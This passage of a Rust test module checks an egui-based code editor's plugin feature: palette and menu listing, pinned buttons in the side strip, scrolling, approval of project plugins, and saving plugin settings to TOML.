        h.app.reopen(&ctx, dir.clone());
        h.frame(vec![]);
        h.app.settings.plugins = vec![plugin("fmt", Mode::File, "true")];
        let settings = h.app.settings.clone();
        let rows = h.ws().plugin_rows(&settings);
        let name = h.ws().project.name.clone();
        assert_eq!(
            rows.iter().map(|r| r.label.clone()).collect::<Vec<_>>(),
            ["fmt".to_owned(), format!("fmt ({name})")]
        );
    }

    #[test]
    fn plugins_are_in_the_palette_and_run_from_it() {
        let mut h = Harness::new("plugin-palette");
        h.app.settings.plugins = vec![plugin("Shout", Mode::Selection, "tr a-z A-Z")];
        h.select(8..12);
        h.press(Key::P, Modifiers::COMMAND | Modifiers::SHIFT);
        h.frame(vec![]);
        h.type_text("shout");
        h.frame(vec![]);
        assert!(h.button("Run plugin Shout").is_some(), "listed by name");
        h.key_with(Key::Enter, Modifiers::NONE);
        h.frame(vec![]);
        h.plugin_idle();
        assert_eq!(h.doc_text(), "package MAIN\n");
    }

    #[test]
    fn the_three_dots_menu_lists_plugins_and_greys_out_what_cannot_run() {
        let mut h = Harness::new("plugin-menu");
        h.app.settings.plugins = vec![
            plugin("Wrap", Mode::Selection, "cat"),
            plugin("gofmt", Mode::File, "true"),
        ];
        h.frame(vec![]);
        // Click ⋮ as a screen reader would.
        h.click(egui_phosphor::regular::DOTS_THREE_VERTICAL);
        h.frame(vec![]);
        for label in ["gofmt", "Wrap", "Plugin Editor…"] {
            assert!(
                h.nodes
                    .iter()
                    .any(|(_, n)| n.label().is_some_and(|l| l.contains(label))),
                "{label} in the menu"
            );
        }
        // Wrap needs a selection: its row is disabled.
        let wrap = h
            .nodes
            .iter()
            .find(|(_, n)| n.label().map(str::trim) == Some("Wrap"))
            .map(|(_, n)| n.is_disabled());
        assert_eq!(wrap, Some(true), "no selection: greyed out");
        let gofmt = h
            .nodes
            .iter()
            .find(|(_, n)| n.label().map(str::trim) == Some("gofmt"))
            .map(|(_, n)| n.is_disabled());
        assert_eq!(gofmt, Some(false));
    }

    fn pinned(name: &str, icon: &str) -> Plugin {
        Plugin {
            icon: icon.into(),
            pinned: true,
            ..plugin(name, Mode::Selection, "tr a-z A-Z")
        }
    }

    /// The button called `name` in the right strip.
    fn in_strip(h: &Harness, name: &str) -> Option<(accesskit::Rect, bool)> {
        let width = f64::from(h.ctx.content_rect().width());
        h.nodes.iter().find_map(|(_, n)| {
            let b = n.bounds()?;
            (n.role() == accesskit::Role::Button && n.label() == Some(name) && b.x0 > width - 60.0)
                .then(|| (b, n.is_disabled()))
        })
    }

    #[test]
    fn pinned_plugins_sit_at_the_top_and_run() {
        let mut h = Harness::new("plugin-pinned");
        h.app.settings.plugins = vec![
            pinned("Shout", "lightning"),
            plugin("Not pinned", Mode::File, "true"),
            pinned("Odd", "no-such-icon"),
        ];
        h.settle();
        assert!(!h.has_button("More tool windows"), "the old … button");
        assert!(!h.has_button("Notifications"), "no bell above them");
        let (shout, disabled) = in_strip(&h, "Shout").expect("pinned");
        let (odd, _) = in_strip(&h, "Odd").expect("an unknown icon still shows");
        // Under the title bar and the breadcrumbs.
        let top = crate::theme::TITLE_BAR_HEIGHT + crate::theme::BREADCRUMB_HEIGHT;
        assert!(shout.y0 < f64::from(top) + 20.0, "at the top: {}", shout.y0);
        assert!(shout.y1 <= odd.y0);
        assert!(in_strip(&h, "Not pinned").is_none());
        // The same rules as the ⋮ menu: nothing is selected.
        assert!(disabled, "greyed out without a selection");
        h.select(8..12);
        assert!(!in_strip(&h, "Shout").unwrap().1);
        let at = egui::pos2(
            ((shout.x0 + shout.x1) / 2.0) as f32,
            ((shout.y0 + shout.y1) / 2.0) as f32,
        );
        h.mouse(at, egui::PointerButton::Primary, 1);
        h.plugin_idle();
        assert_eq!(h.doc_text(), "package MAIN\n");
        // Unpinned, it goes.
        h.app.settings.plugins[0].pinned = false;
        h.frame(vec![]);
        assert!(in_strip(&h, "Shout").is_none());
    }

    #[test]
    fn a_long_list_of_pinned_plugins_scrolls() {
        let mut h = Harness::new("plugin-pinned-many");
        h.app.settings.plugins = (0..60).map(|i| pinned(&format!("p{i}"), "")).collect();
        h.settle();
        let bottom = f64::from(h.ctx.content_rect().height());
        let visible = |h: &Harness, name: &str| {
            in_strip(h, name).is_some_and(|(b, _)| b.y0 >= 0.0 && b.y1 <= bottom)
        };
        assert!(visible(&h, "p0") && !visible(&h, "p59"));
        let (first, _) = in_strip(&h, "p0").unwrap();
        let over = egui::pos2(first.x0 as f32 + 10.0, first.y1 as f32 + 60.0);
        for _ in 0..30 {
            h.frame(vec![
                Event::PointerMoved(over),
                Event::MouseWheel {
                    unit: egui::MouseWheelUnit::Point,
                    delta: egui::vec2(0.0, -200.0),
                    phase: egui::TouchPhase::Move,
                    source: egui::MouseWheelSource::Unknown,
                    modifiers: Modifiers::NONE,
                },
            ]);
        }
        h.settle();
        assert!(visible(&h, "p59"), "{:?}", in_strip(&h, "p59"));
        assert!(!visible(&h, "p0"), "scrolled away");
    }

    #[test]
    fn an_unapproved_project_plugin_cannot_run_from_its_pin() {
        let mut h = Harness::new("plugin-pinned-project");
        let dir = h.dir.clone();
        crate::plugins::save_project(&dir, &[pinned("tidy", "wrench")]).unwrap();
        h.app.reopen(&h.ctx.clone(), dir.clone());
        h.frame(vec![]);
        h.ws().editor.open(&dir.join("main.go"));
        h.settle();
        h.select(8..12);
        assert!(in_strip(&h, "tidy").expect("shown").1, "but greyed out");
        h.click("tidy");
        assert!(h.ws().plugins.running().is_none());
        assert_eq!(h.doc_text(), "package main\n");
        h.app.handle(&h.ctx.clone(), Action::ApprovePlugins);
        h.frame(vec![]);
        h.frame(vec![]);
        assert!(!in_strip(&h, "tidy").unwrap().1);
        h.click("tidy");
        h.plugin_idle();
        assert_eq!(h.doc_text(), "package MAIN\n");
    }

    #[test]
    fn icons_and_pins_are_kept_in_both_files() {
        let mine = pinned("Shout", "lightning");
        let s = crate::settings::Settings {
            plugins: vec![mine.clone()],
            ..Default::default()
        };
        let text = toml::to_string_pretty(&s).unwrap();
        let back = crate::settings::Settings::from_toml(&text).unwrap();
        assert_eq!(back.plugins, std::slice::from_ref(&mine));
        let dir = tempfile::tempdir().unwrap();
        crate::plugins::save_project(dir.path(), std::slice::from_ref(&mine)).unwrap();
        assert_eq!(crate::plugins::load_project(dir.path()).0, [mine]);
        // Plugins from before have neither, and don't gain them by being saved.
        let old = "[[plugins]]\nname = \"x\"\ncommand = \"true\"\n";
        let old = crate::settings::Settings::from_toml(old).unwrap();
        assert!(!old.plugins[0].pinned && old.plugins[0].icon.is_empty());
        let text = toml::to_string_pretty(&old).unwrap();
        assert!(
            !text.contains("pinned") && !text.contains("icon ="),
            "{text}"
        );
    }

    #[test]
    fn plugin_settings_survive_a_round_trip_through_settings_toml() {
        let mut s = crate::settings::Settings {
            plugins: vec![Plugin {
                shortcut: "Ctrl+Alt+F".into(),
                files: "*.go".into(),
                on_save: true,
                ..plugin("gofmt", Mode::File, "gofmt -w \"$FILE\"\n# two lines")
            }],
            ..Default::default()
        };
        s.plugin_timeout_secs = 90;
        s.approved_plugins
            .insert("/p".into(), "[[plugins]]\nname = \"x\"\n".into());
        let text = toml::to_string_pretty(&s).unwrap();
        assert!(text.contains("[[plugins]]"), "{text}");
        assert_eq!(crate::settings::Settings::from_toml(&text).unwrap(), s);
        // Older files without any of it still load.
        let old = crate::settings::Settings::from_toml("[editor]\ntab_width = 2\n").unwrap();
        assert!(old.plugins.is_empty() && old.plugin_timeout_secs == 30);
    }
}
